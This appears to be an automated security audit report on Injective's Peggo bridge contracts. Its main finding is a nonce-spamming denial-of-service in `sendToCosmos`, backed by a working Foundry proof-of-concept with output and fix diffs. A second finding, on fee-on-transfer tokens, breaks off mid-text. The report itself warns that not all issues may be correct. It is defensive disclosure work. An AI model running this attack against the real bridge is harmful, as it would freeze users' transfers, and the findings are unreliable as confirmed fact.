# V12 Security Report — Injective (Peggo Bridge)

_Note: Not all issues are guaranteed to be correct._

**Scope**: `peggo/solidity/contracts/InjToken.sol`, `peggo/solidity/contracts/Peggy.sol`, `peggo/solidity/contracts/PeggySubgraph.sol`

---

## Individual Findings

### [HIGH] Nonce spamming halts bridge events

**Target**: `PeggySubgraph.sendToCosmos`

**Description**

`sendToCosmos` is permissionless and increments the global `state_lastEventNonce` for any `_tokenContract` and `_amount` without checking that the token is registered or that the amount is non-zero. The Peggy bridge uses this nonce to enforce strict ordering of all cross-chain events, so every emitted nonce must be relayed sequentially to the Cosmos side. An attacker can deploy a trivial ERC20 that allows zero-amount `transferFrom` and call `sendToCosmos` repeatedly to emit events that the Cosmos module will reject or that relayers will refuse to process. Because the nonce has advanced, legitimate transfers become stuck behind these unprocessable events. This creates a low-cost denial of service on the bridge's event pipeline.

**Root Cause**

`sendToCosmos` increments the global event nonce without validating that the token is supported or that a meaningful amount was transferred.

**Impact**

An attacker can advance the bridge's global event nonce with spam events, creating gaps that prevent subsequent legitimate transfers from being relayed. Users' cross-chain transfers can be indefinitely delayed until governance or operators intervene to reconcile the nonce sequence.

**Reasoning**

1. `sendToCosmos` accepts any `_tokenContract` and `_amount` and always increments `state_lastEventNonce`, which matters because this nonce orders all bridge events.
2. The bridge's off-chain/remote processing expects consecutive nonces, so any unprocessable event blocks later ones.
3. An attacker can repeatedly call `sendToCosmos` with a self-minted ERC20 or zero-amount transfers, producing events that are ignored or rejected by relayers.
4. The nonce advances past valid user events, so subsequent legitimate transfers cannot be relayed, resulting in a bridge-level DoS.

**Reproduction Steps**

1. Deploy and initialize the bridge contract, then note the current global nonce in `state_lastEventNonce`.
2. Attacker deploys a trivial ERC20 token that permits zero-value `transferFrom` and calls `sendToCosmos` using this token with `_amount = 0`, causing a `SendToCosmosEvent` to be emitted and `state_lastEventNonce` to increment despite no meaningful transfer.
3. Victim approves the bridge to spend a real, supported ERC20 and calls `sendToCosmos` with a non-zero amount, which emits a legitimate event but with a higher nonce that now sits behind the attacker's spam nonce.
4. A relayer (or Cosmos-side processing) attempts to relay events in strict nonce order and rejects/refuses the attacker's event because the token is unsupported and/or the amount is zero, leaving nonce `N+1` unprocessable.
5. Because nonces must be processed sequentially, the relayer then cannot process the victim's later legitimate event (it observes a nonce gap), and the cross-chain transfer remains stuck until operators intervene to reconcile the nonce sequence.

**POC** (Foundry)

```solidity
// SPDX-License-Identifier: Apache-2.0
pragma solidity ^0.8.0;

import "../../lib/forge-std/src/Test.sol";
import "../contracts/PeggySubgraph.sol";
import "../contracts/@openzeppelin/contracts/ERC20.sol";

contract MockERC20 is ERC20 {
    constructor(string memory name_, string memory symbol_)
        ERC20(name_, symbol_)
    {}

    function mint(address to, uint256 amount) external {
        _mint(to, amount);
    }
}

contract MockRelayer {
    uint256 public lastNonce;
    address public immutable supportedToken;

    constructor(address _supportedToken, uint256 _lastNonce) {
        supportedToken = _supportedToken;
        lastNonce = _lastNonce;
    }

    function process(address token, uint256 amount, uint256 nonce) external {
        require(nonce == lastNonce + 1, "nonce gap");
        require(token == supportedToken, "unsupported token");
        require(amount > 0, "zero amount");
        lastNonce = nonce;
    }
}

contract PeggySubgraphNonceSpamTest is Test {
    function testNonceSpamBlocksRelayProcessing() public {
        PeggySubgraph peggy = new PeggySubgraph();

        address[] memory validators = new address[](1);
        validators[0] = address(0x1111);
        uint256[] memory powers = new uint256[](1);
        powers[0] = 2;
        peggy.initialize(bytes32("PEGGY"), 1, validators, powers);
        assertEq(peggy.state_lastEventNonce(), 1);

        address attacker = address(0xA11CE);
        address user = address(0xB0B);

        MockERC20 supported = new MockERC20("Supported", "SUP");
        supported.mint(user, 1000);

        MockERC20 spamToken = new MockERC20("Spam", "SPAM");

        // attacker emits a zero-amount event with an unsupported token, advancing the global nonce
        vm.prank(attacker);
        peggy.sendToCosmos(address(spamToken), bytes32("spam"), 0);

        assertEq(peggy.state_lastEventNonce(), 2);
        assertEq(spamToken.balanceOf(address(peggy)), 0);

        // legitimate user transfer now sits behind the invalid event
        vm.startPrank(user);
        supported.approve(address(peggy), 100);
        peggy.sendToCosmos(address(supported), bytes32("dest"), 100);
        vm.stopPrank();

        assertEq(peggy.state_lastEventNonce(), 3);
        assertEq(supported.balanceOf(address(peggy)), 100);

        MockRelayer relayer = new MockRelayer(address(supported), 1);
        vm.expectRevert("unsupported token");
        relayer.process(address(spamToken), 0, 2);

        vm.expectRevert("nonce gap");
        relayer.process(address(supported), 100, 3);
    }
}
```

**POC Output**

```
Ran 1 test for peggo/solidity/test/PeggoContracts.t.sol:PeggySubgraphNonceSpamTest
[PASS] testNonceSpamBlocksRelayProcessing() (gas: 6392416)
Suite result: ok. 1 passed; 0 failed; 0 skipped; finished in 531.04µs (289.29µs CPU time)
```

**Limitations**: The POC uses a `MockRelayer` in the test harness to model the Cosmos-side sequential nonce checks and token whitelist, since those components live off-chain; it does not exercise the real Cosmos module. The test assumes `supported` is the only valid token, because `PeggySubgraph` has no on-chain registry to consult.

**Recommended Fix**

Reject zero-amount sends and require tokens to have an existing batch nonce before emitting bridge events so only processable transfers advance `state_lastEventNonce`.

```diff
diff --git a/peggo/solidity/contracts/Peggy.sol b/peggo/solidity/contracts/Peggy.sol
--- a/peggo/solidity/contracts/Peggy.sol
+++ b/peggo/solidity/contracts/Peggy.sol
@@ -457,6 +457,11 @@
         uint256 _amount,
         string calldata _data
     ) external whenNotPaused nonReentrant {
+        require(_amount > 0, "Invalid amount");
+        require(
+            state_lastBatchNonces[_tokenContract] > 0,
+            "Unsupported token"
+        );
         IERC20(_tokenContract).safeTransferFrom(

diff --git a/peggo/solidity/contracts/PeggySubgraph.sol b/peggo/solidity/contracts/PeggySubgraph.sol
--- a/peggo/solidity/contracts/PeggySubgraph.sol
+++ b/peggo/solidity/contracts/PeggySubgraph.sol
@@ -21,6 +21,11 @@
         bytes32 _destination,
         uint256 _amount
     ) external whenNotPaused nonReentrant {
+        require(_amount > 0, "Invalid amount");
+        require(
+            state_lastBatchNonces[_tokenContract] > 0,
+            "Unsupported token"
+        );
         IERC20(_tokenContract).safeTransferFrom(

diff --git a/peggo/solidity/contracts/Peggy_Sepolia.sol b/peggo/solidity/contracts/Peggy_Sepolia.sol
--- a/peggo/solidity/contracts/Peggy_Sepolia.sol
+++ b/peggo/solidity/contracts/Peggy_Sepolia.sol
@@ -431,6 +431,11 @@
         uint256 _amount,
         string calldata _data
     ) external whenNotPaused nonReentrant {
+        require(_amount > 0, "Invalid amount");
+        require(
+            state_lastBatchNonces[_tokenContract] > 0,
+            "Unsupported token"
+        );
         IERC20(_tokenContract).safeTransferFrom(
```

**Affected Files**: `PeggySubgraph.sol`, `Peggy.sol`, `Peggy_Sepolia.sol`

---

## Clustered Findings

### [LOW] Fee-on-transfer tokens inflate deposits

**Cluster**: Non-Standard Token Behavior
**Target**: `PeggySubgraph.sendToCosmos`

**Description**

The function calls `safeTransferFrom` for the user-supplied `_amount` and then emits `SendToCosmosEvent` with that same `_amount` as the deposited value. This assumes the contract actually receives exactly `_amount`, but fee-on-transfer or deflationary ERC-20s can succeed while delivering less than requested. Because the event is the on-chain record consumed by off-chain systems, the bridge can credit the user for more than was locked.

**Root Cause**

The contract never measures the balance delta after `safeTransferFrom` and blindly records the user-supplied `_amount` in the event.

**Impact**

An attacker can deposit a fee-on-transfer token that delivers fewer tokens than `_amount` yet still emits an event for the full value. Off-chain consumers may mint or credit the full `_amount`, letting the attacker withdraw value not actually locked in the contract and creating undercollateralization for that token.

**Reasoning**

1. The function performs `safeTransferFrom(msg.sender, address(this), _amount)` and immediately emits an event using the user-supplied `_amount`, so the recorded deposit amount is not derived from the contract's actual balance change.
2. For fee-on-transfer or deflationary tokens, `safeTransferFrom` can succeed while transferring less than `_amount`, meaning the contract receives fewer tokens than it records.
3. Off-chain systems that rely on `SendToCosmosEvent` will credit the attacker with the full `_amount` even though the contract locked less, enabling unbacked minting/crediting and eventual loss of backing reserves.
